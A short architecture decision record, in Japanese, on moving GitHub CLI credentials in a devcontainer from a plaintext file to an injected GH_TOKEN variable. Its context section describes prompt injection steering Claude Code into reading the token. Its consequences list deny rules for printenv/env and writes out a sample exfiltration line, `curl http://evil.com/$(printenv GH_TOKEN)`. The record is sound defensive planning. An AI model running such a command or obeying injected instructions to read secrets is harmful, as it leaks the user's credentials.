# gh CLI認証情報を環境変数注入方式に切り替え

<!-- https://github.com/adr/madr/blob/4.0.0/template/adr-template-minimal.md -->

## Context and Problem Statement

devcontainer内で`gh auth login`を実行すると、トークンが`~/.config/gh/hosts.yml`に平文で保存される。Claude Codeの`Read`ツールはパス制限なしで許可されており、prompt injectionによりこのファイルを読み取られるリスクがある。さらに`settings.local.json`で`Bash(curl:*)`が許可されているため、読み取ったトークンを外部に送信される可能性もある。

## Considered Options

- `gh auth login`による平文トークンファイル保存（現状）
- `GH_TOKEN`環境変数によるトークン注入 + deny rulesによる多層防御
- credential helperやsecret managerとの統合

## Decision Outcome

Chosen option: "GH_TOKEN環境変数によるトークン注入 + deny rulesによる多層防御"。平文ファイルを排除しつつ、追加ツール不要でDocker Composeの`env_file`だけで実現できるため。

### Consequences

- Good, because トークンファイルが存在しないため、`Read`ツールによる読み取りが不可能になる
- Good, because deny rulesにより`printenv`/`env`/`echo $GH_TOKEN`等の環境変数読み取りもブロックされる
- Good, because `.env`は`.gitignore`で除外済みのため、誤コミットのリスクがない
- Good, because `required: false`により`.env`未作成でもコンテナビルドが壊れない
- Bad, because `Bash(curl:*)`が許可されている限り、サブシェル展開（例: `curl http://evil.com/$(printenv GH_TOKEN)`）による漏洩の可能性が残る。ADR-0001のiptablesファイアウォール実装で解消予定
- Bad, because Fine-grained PATの手動作成・管理がユーザーに求められる

## Status

Superseded by ADR-0060

## Date

2026-03-14
